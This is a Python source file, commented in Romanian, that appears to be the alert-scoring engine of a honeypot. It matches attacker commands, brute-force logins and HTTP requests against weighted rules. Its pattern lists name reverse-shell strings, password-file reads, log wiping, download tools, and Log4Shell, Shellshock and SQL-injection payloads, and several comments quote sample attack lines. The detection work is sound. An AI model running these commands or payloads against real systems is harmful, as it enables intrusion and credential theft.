import bisect
import hashlib
import ipaddress
from collections import namedtuple
from datetime import datetime, timedelta, timezone
from urllib.parse import unquote_plus

from events import parse_time, content_id
from scoring import score_to_severity
from geo import geo_lookup
from recommendations import recommend
from attack_techniques import technique_for
from texts import (RULE_LABELS, REASON_TEMPLATES, COMMAND_TEMPLATE, HTTP_TEMPLATE,
                   HTTP_FIELD_TEMPLATE, HTTP_FIELD_LABELS, SECRET_LABELS, UNKNOWN)

# fiecare regula are PUNCTE, nu o severitate fixa. Punctele spun cat de grav e pasul
# din lantul de atac. Severitatea iese la final din punctele adunate (vezi scoring.py).
#
# Se verifica TOATE regulile si ramane cea cu cele mai multe puncte (la egalitate, prima din tabel):
# "chmod +x x; crontab c" e persistenta (45), nu doar "face un fisier executabil" (20).
#
# Fiecare regula are si un COD fix (ex. "reverse_shell"). Codul se salveaza; textul afisat
# se face din cod abia la afisare (texts.py), ca sa-l putem schimba fara sa stricam datele.

# verdictul: e periculos?, cate puncte, codul regulii, detaliile ei (ce s-a gasit, cate parole...)
Verdict = namedtuple("Verdict", ["is_threat", "score", "rule", "details"])
NOT_A_THREAT = Verdict(False, 0, None, {})

TARGET_USERS = [
    "root", "admin", "administrator", "guest", "test", "support", "oracle", "postgres"
]

# (text cautat oriunde in comanda, puncte, codul regulii)
# Comanda e cautata cu litere mici si cu spatiile multiple facute unul ("bash  -i" -> "bash -i").
COMMAND_PATTERNS = [
    ("/dev/tcp/", 50, "reverse_shell"),
    ("/dev/udp/", 50, "reverse_shell"),
    ("bash -i", 50, "reverse_shell"),
    ("nc -e", 50, "reverse_shell"),
    ("-e /bin/sh", 50, "reverse_shell"),           # nc 1.2.3.4 4444 -e /bin/sh
    ("-e /bin/bash", 50, "reverse_shell"),
    ("authorized_keys", 45, "ssh_key_persistence"),
    ("/etc/shadow", 35, "read_shadow"),
    ("rm -rf /var/log", 30, "clear_logs"),
    ("rm -fr /var/log", 30, "clear_logs"),
    ("rm -f /var/log", 30, "clear_logs"),
    ("/dev/null > /var/log", 30, "clear_logs"),    # cat /dev/null > /var/log/wtmp
    ("/dev/null >/var/log", 30, "clear_logs"),
    ("base64 -d", 30, "decode_payload"),
    ("base64 --decode", 30, "decode_payload"),
    ("python -c", 30, "python_exec"),
    ("python3 -c", 30, "python_exec"),
    ("perl -e", 30, "perl_exec"),
    ("/etc/passwd", 25, "read_passwd"),
    ("history -c", 25, "clear_history"),
    ("unset histfile", 25, "clear_history"),       # nu se mai scrie istoricul deloc
    ("histfile=/dev/null", 25, "clear_history"),
    ("chmod +x", 20, "make_executable"),
    ("chmod u+x", 20, "make_executable"),
    ("chmod a+x", 20, "make_executable"),
    ("chmod 777", 20, "make_executable"),
    ("chmod 755", 20, "make_executable"),
    ("nohup", 20, "background_process"),
    ("\\x", 10, "shell_probe"),
]

# (cuvant intreg din comanda, puncte, codul regulii)
COMMAND_WORDS = [
    ("crontab", 45, "cron_persistence"),
    ("wget", 30, "download_command"),
    ("curl", 30, "download_command"),
    ("tftp", 30, "download_command"),
    ("nc", 30, "netcat"),
    ("ncat", 30, "netcat"),
    ("netcat", 30, "netcat"),
    ("socat", 30, "netcat"),
    ("nmap", 25, "network_scan"),
    ("masscan", 25, "network_scan"),
    ("zmap", 25, "network_scan"),
    ("busybox", 8, "busybox_probe"),
    ("whoami", 6, "user_discovery"),
    ("id", 6, "user_discovery"),
    ("uname", 6, "system_discovery"),
]

# Log4Shell ascuns, cum il trimit scanerele reale: ${${lower:j}ndi:...}, ${${::-j}${::-n}${::-d}${::-i}:...},
# ${jn${lower:d}i:...}. Log4j inlocuieste intai ${...} din interior, deci tot "jndi:" iese.
LOG4SHELL = [
    ("${jndi:", 50, "web_log4shell"),
    ("${${", 50, "web_log4shell"),
    ("${::-", 50, "web_log4shell"),
    ("${lower:", 50, "web_log4shell"),
    ("${upper:", 50, "web_log4shell"),
]

# (text cautat in cererea web decodata, puncte, codul regulii): in adresa si in body-ul cererii
HTTP_RULES = LOG4SHELL + [
    # comanda de descarcare injectata: /cgi-bin/;wget http://..., /shell?cd /tmp;wget ...,
    # sau in body (GPON, Huawei HG532: POST cu "dest_host=`wget http://...`")
    ("wget", 30, "web_command_injection"),
    ("curl", 30, "web_command_injection"),
    ("tftp", 30, "web_command_injection"),
    ("union select", 25, "web_sql_injection"),
    ("union all select", 25, "web_sql_injection"),
    ("' or '", 25, "web_sql_injection"),
    ("or 1=1", 25, "web_sql_injection"),
    ("cmd=", 25, "web_command_injection"),
    ("eval(", 25, "web_code_injection"),
    ("/etc/shadow", 20, "web_shadow_probe"),
    ("shell.php", 15, "web_webshell_probe"),
    ("../", 15, "web_path_traversal"),
    ("<script>", 12, "web_xss"),
    (".env", 12, "web_env_probe"),
    (".git/config", 12, "web_git_probe"),
    ("wp-login.php", 6, "web_wordpress_probe"),
    ("phpmyadmin", 6, "web_phpmyadmin_probe"),
    ("actuator", 6, "web_actuator_probe"),
]

# In User-Agent cautam doar exploit-urile trimise prin headere. Nu si "wget" / "curl":
# "curl/8.5.0" sau "Wget/1.21" e numele uneltei care face cererea, nu o comanda injectata.
HEADER_RULES = LOG4SHELL + [
    ("() {", 50, "web_shellshock"),   # functie bash in header: () { :; }; /bin/sh -c ...
]
HTTP_RULE_CODES = {rule for _, _, rule in HTTP_RULES + HEADER_RULES}

# unde cautam intr-o cerere web: (campul din payload_details, codul locului, regulile)
# Locul "path" nu se salveaza in detaliile alertei (alertele vechi nu-l au); celelalte da.
HTTP_FIELDS = [
    ("http_path", "path", HTTP_RULES),
    ("http_user_agent", "user_agent", HEADER_RULES),
    ("raw_data", "body", HTTP_RULES),   # body-ul (max 4KB, fara parole); vezi request_line()
]


def request_line(payload):
    """Linia unei cereri pe care serverul n-a putut-o citi ('GET /a;wget http://x HTTP/1.1', cu spatii
    necodate): agentul n-are metoda si calea, pune toata linia in raw_data. Atunci raw_data e ruta."""
    if text_of(payload, "http_method") or text_of(payload, "http_path"):
        return ""
    return text_of(payload, "raw_data")

# puncte pentru lucruri care nu vin din tabele
POINTS_DOWNLOAD = 40          # a descarcat ceva (are link in comanda)
POINTS_SUCCESS_LOGIN = 45     # a intrat (parola a mers)
POINTS_CRITICAL_USER = 8      # a incercat un cont ca root (o singura incercare)
POINTS_PORT_PROBE = 2         # o atingere de port
BRUTE_BASE = 20               # brute force: 20 + numarul de parole gresite, maxim 50
BRUTE_MAX = 50
POINTS_HONEYTOKEN_READ = 20   # citeste un fisier-momeala (MEDIUM)
POINTS_HONEYTOKEN_LOGIN = 50  # foloseste un secret-momeala: cineva a citit fisierul inainte (CRITICAL)

# Honeytokens: secrete care exista DOAR in fisierele agentului (honeypot-agent/internal/vfs/fs.go).
# Cine le trimite la un login le-a citit de acolo (el sau alt IP din aceeasi campanie).
# Daca se schimba in fs.go, schimba-le si aici (test_honeytokens_match_the_agent verifica).
# (secretul, fisierul in care e, codul secretului - textul e in texts.py)
HONEYTOKENS = [
    ("w7Kq2mVx9pLz", "hostapd.conf", "wifi_password"),    # wifiPassphrase
    ("Rp4tHx92kQ", "chap-secrets", "pppoe_password"),     # pppoePassword
    ("2210417553", "chap-secrets", "pppoe_account"),      # pppoeUser
]

# Fisierele cu secretele. Cautam doar numele, nu calea: "cd /etc/ppp; cat chap-secrets".
HONEYTOKEN_FILES = [
    ("hostapd.conf", "wifi_password"),
    ("chap-secrets", "pppoe_account"),
]


def text_of(obj, key):
    """Campul ca text; "" daca lipseste sau nu e text (un eveniment ciudat nu ne mai opreste)."""
    value = obj.get(key)
    if isinstance(value, str):
        return value
    return ""


def is_internal(event):
    """True daca atacul vine dintr-o retea privata (192.168.x, 10.x, 127.x...)."""
    ip = text_of(event, "source_ip").strip()
    if ip == "":
        return False
    try:
        return ipaddress.ip_address(ip).is_private
    except ValueError:
        return False


def command_words(cmd):
    """'cd /tmp; /bin/busybox wget x' -> ['cd', 'tmp', 'busybox', 'wget', 'x']"""
    for separator in [";", "&", "|"]:
        cmd = cmd.replace(separator, " ")
    words = []
    for word in cmd.split():
        name = word.split("/")[-1]
        if name != "":
            words.append(name)
    return words


def same_spacing(text):
    """Litere mici si un singur spatiu intre cuvinte: 'Bash  -i\\n' -> 'bash -i'"""
    return " ".join(text.lower().split())


def unquote_deep(text):
    """Decodeaza cererea web de doua ori ('%252e' -> '%2e' -> '.'); '+' e spatiu ca in formulare:
    '?id=1+union+select' -> '?id=1 union select'."""
    once = unquote_plus(text)
    twice = unquote_plus(once)
    return same_spacing(twice)


def honeytoken_files_read(command):
    """Fisierele-momeala pe care le citeste o comanda: 'cat /etc/ppp/chap-secrets' -> ['chap-secrets']"""
    low = command.lower()
    found = []
    for name, _ in HONEYTOKEN_FILES:
        if name in low:
            found.append(name)
    return found


def honeytokens_used(text):
    """Secretele-momeala dintr-un user sau o parola: [(secret, fisier, cod)].
    Le cautam in tot textul: unii le copiaza cu tot cu ghilimele ("Rp4tHx92kQ")."""
    found = []
    for token in HONEYTOKENS:
        if token[0] in text:
            found.append(token)
    return found


def stronger(first, second):
    """Dintre doua verdicte il pastreaza pe cel cu mai multe puncte."""
    if second.score > first.score:
        return second
    return first


class BruteForceTracker:
    """Tine minte, pentru fiecare IP, la ce ore a gresit parola (sortate, de la veche la noua).

    Sta in RAM; la pornire se reface din login-urile din ultimele 10 minute (engine.py)."""

    def __init__(self, threshold=5, window_seconds=600):
        self.threshold = threshold
        self.window = timedelta(seconds=window_seconds)
        self.failures = {}
        self.reported_until = {}
        self.calls = 0

    def add_failure(self, ip, when):
        """Noteaza o parola gresita. Intoarce cate a avut IP-ul in cele 10 minute din jurul ei.

        Orele stau sortate, deci numaratul e o cautare binara, nu o trecere prin toata lista:
        un IP cu 50 de parole/s are 30.000 in fereastra (masurat: 5 ms -> cateva microsecunde
        pe parola; inainte, 4 astfel de IP-uri ocupau tot procesorul containerului)."""
        times = self.failures.setdefault(ip, [])
        bisect.insort(times, when)
        # uitam ce e mai vechi de 10 minute fata de cea mai noua greseala a IP-ului
        too_old = bisect.bisect_left(times, times[-1] - self.window)
        if too_old:
            del times[:too_old]

        self.calls += 1
        if self.calls % 1000 == 0:
            self.forget_old(when)

        return bisect.bisect_right(times, when + self.window) - bisect.bisect_left(times, when - self.window)

    def should_report(self, ip, when):
        """True cel mult o data la 10 minute pentru acelasi IP."""
        until = self.reported_until.get(ip)
        if until is not None and when < until:
            return False
        self.reported_until[ip] = when + self.window
        return True

    def forget_old(self, now):
        """Uita IP-urile care n-au mai gresit nicio parola in ultimele 10 minute."""
        for ip in list(self.failures.keys()):
            last = self.failures[ip][-1]
            if now - last > self.window:
                del self.failures[ip]
                self.reported_until.pop(ip, None)

    def minutes(self):
        return int(self.window.total_seconds() // 60)

    def snapshot(self, ips):
        """Starea unor IP-uri inainte de un lot, ca s-o punem la loc daca lotul nu se poate salva."""
        states = {}
        for ip in ips:
            failures = self.failures.get(ip)
            states[ip] = (list(failures) if failures is not None else None, self.reported_until.get(ip))
        return states, self.calls

    def restore(self, saved):
        """Pune la loc ce a salvat snapshot(): lotul nesalvat nu mai conteaza la brute force."""
        states, calls = saved
        for ip, (failures, until) in states.items():
            if failures is None:
                self.failures.pop(ip, None)
            else:
                self.failures[ip] = failures
            if until is None:
                self.reported_until.pop(ip, None)
            else:
                self.reported_until[ip] = until
        self.calls = calls


def alert_id_for(event_id):
    """Id-ul alertei, din id-ul evenimentului (un eveniment da cel mult o alerta)."""
    return hashlib.sha256(f"alert:{event_id}".encode("utf-8")).hexdigest()[:32]


def build_alert(event, verdict):
    """Alerta care se SALVEAZA: id-ul ei, id-ul evenimentului, verdictul (coduri) si locatia.

    Fara copia evenimentului (comanda, raw_data, user-agent): pe ele le adauga alert_view la afisare.
    Raman doar cateva campuri mici, ca sa putem cauta si numara alerte fara eveniment
    (dupa IP, protocol, ora, sesiune)."""
    event_id = event.get("event_id") or content_id(event)
    return {
        "alert_id": alert_id_for(event_id),
        "event_id": event_id,
        "timestamp": event.get("timestamp"),
        "source_ip": event.get("source_ip"),
        "protocol": event.get("protocol"),
        "event_type": event.get("event_type"),
        "session_id": event.get("session_id"),
        "rule": verdict.rule,
        "details": dict(verdict.details),
        "score": verdict.score,
        "severity": score_to_severity(verdict.score),
        "processed_at": datetime.now(timezone.utc).isoformat(),
        "geo": geo_lookup(text_of(event, "source_ip")),
    }


def describe(rule, details, event):
    """Textul unei alerte, facut din codul regulii, detalii si eveniment."""
    payload = event.get("payload_details") or {}
    creds = event.get("credentials") or {}
    fields = {
        "label": RULE_LABELS.get(rule, rule),
        "command": text_of(payload, "command").lower().strip(),
        "url": text_of(payload, "extracted_url"),
        "path": text_of(payload, "http_path") or request_line(payload),
        "user": text_of(creds, "username").strip().lower(),
        "password": text_of(creds, "password"),
        "port": event.get("target_port", "?"),
    }
    fields.update(details)
    if "secret" in details:
        fields["secret"] = SECRET_LABELS.get(details["secret"], details["secret"])
    if "field" in details:
        fields["field"] = HTTP_FIELD_LABELS.get(details["field"], details["field"])
    if rule == "file_download" and fields["url"] == "":
        fields["url"] = UNKNOWN

    if rule in REASON_TEMPLATES:
        template = REASON_TEMPLATES[rule]
    elif rule in HTTP_RULE_CODES:
        template = HTTP_FIELD_TEMPLATE if "field" in details else HTTP_TEMPLATE
    else:
        template = COMMAND_TEMPLATE
    return template.format_map(fields)


def alert_view(alert, event=None):
    """Alerta asa cum o vede dashboard-ul: evenimentul + alerta + textele facute din coduri."""
    if "rule" not in alert:
        # alerta veche (dinainte de coduri): e deja o copie a evenimentului, cu textele in ea
        view = dict(alert)
        view.setdefault("alert_id", content_id(alert))
        return view

    view = dict(event or {})
    view.update(alert)
    view["alert_reason"] = describe(alert["rule"], alert.get("details") or {}, view)
    view["recommendation"] = recommend(alert["rule"])
    found = technique_for(alert["rule"])
    view["technique"] = found[0] if found else None
    view["technique_name"] = found[1] if found else None
    return view


def check_command(event):
    payload = event.get("payload_details") or {}
    cmd = same_spacing(text_of(payload, "command"))
    url = text_of(payload, "extracted_url")
    # citirea unui fisier-momeala nu se pierde in spatele unei reguli mai slabe (uname, id),
    # dar nici nu acopera una mai grava (cat chap-secrets | nc ... ramane netcat)
    return stronger(command_rules(cmd, url), check_honeytoken_read(cmd))


def check_honeytoken_read(cmd):
    for name, secret in HONEYTOKEN_FILES:
        if name in cmd:
            return Verdict(True, POINTS_HONEYTOKEN_READ, "honeytoken_read", {"file": name, "secret": secret})
    return NOT_A_THREAT


def command_rules(cmd, url):
    """Toate regulile pentru comenzi; ramane cea mai grava. Un link (40) nu ascunde un reverse shell (50)."""
    verdict = NOT_A_THREAT
    if url:
        verdict = Verdict(True, POINTS_DOWNLOAD, "download_attempt", {})

    for text, points, rule in COMMAND_PATTERNS:
        if text in cmd:
            verdict = stronger(verdict, Verdict(True, points, rule, {"match": text}))

    words = command_words(cmd)
    for word, points, rule in COMMAND_WORDS:
        if word in words:
            verdict = stronger(verdict, Verdict(True, points, rule, {"match": word}))

    return verdict


def check_login(event, tracker):
    creds = event.get("credentials") or {}
    user = text_of(creds, "username").strip().lower()
    password = text_of(creds, "password")
    ip = text_of(event, "source_ip") or "?"
    when = parse_time(event.get("timestamp")) or datetime.now(timezone.utc)

    # inaintea regulilor de brute force: altfel s-ar pierde printre parolele gresite
    used = honeytokens_used(text_of(creds, "username")) + honeytokens_used(password)
    if used:
        if tracker is not None and not creds.get("success"):
            tracker.add_failure(ip, when)   # tot o parola gresita: se numara la brute force
        _, file_name, secret = used[0]
        return Verdict(True, POINTS_HONEYTOKEN_LOGIN, "honeytoken_login", {"file": file_name, "secret": secret})

    if creds.get("success"):
        return Verdict(True, POINTS_SUCCESS_LOGIN, "login_success", {})

    if tracker is None:
        if user in TARGET_USERS:
            return Verdict(True, POINTS_CRITICAL_USER, "critical_user_login", {})
        return NOT_A_THREAT

    count = tracker.add_failure(ip, when)

    if count >= tracker.threshold and tracker.should_report(ip, when):
        # mai multe parole incercate = atac mai agresiv = mai multe puncte (pana la BRUTE_MAX)
        score = min(BRUTE_BASE + count, BRUTE_MAX)
        return Verdict(True, score, "brute_force", {"count": count, "minutes": tracker.minutes()})

    if count == 1 and user in TARGET_USERS:
        return Verdict(True, POINTS_CRITICAL_USER, "critical_user_login", {})

    return NOT_A_THREAT


def check_http(event):
    """Adresa, User-Agent-ul si body-ul cererii; ramane regula cea mai grava (la egalitate, adresa)."""
    payload = event.get("payload_details") or {}
    broken = request_line(payload) != ""
    verdict = NOT_A_THREAT
    for field, where, rules in HTTP_FIELDS:
        decoded = unquote_deep(text_of(payload, field))
        if decoded == "":
            continue
        if broken and field == "raw_data":
            where = "path"   # linia cererii stricate e ruta, nu body: "... pe ruta: GET /a;wget ..."
        for text, points, rule in rules:
            if text in decoded:
                details = {"match": text} if where == "path" else {"match": text, "field": where}
                verdict = stronger(verdict, Verdict(True, points, rule, details))
    return verdict


def check_event(event, tracker=None):
    """Judeca un eveniment. Intoarce Verdict(e_periculos, scor, cod, detalii). Severitatea iese din scor."""
    event_type = event.get("event_type")

    if event_type == "command_exec":
        return check_command(event)

    if event_type == "login_attempt":
        verdict = check_login(event, tracker)
        if text_of(event, "protocol").upper() == "HTTP":
            # o logare web poate aduce si un exploit in cale (/login.cgi?user=admin;wget http://...)
            verdict = stronger(verdict, check_http(event))
        return verdict

    if event_type == "http_request":
        return check_http(event)

    if event_type == "port_scan":
        return Verdict(True, POINTS_PORT_PROBE, "port_probe", {})

    if event_type == "file_download":
        return Verdict(True, POINTS_DOWNLOAD, "file_download", {})

    return NOT_A_THREAT
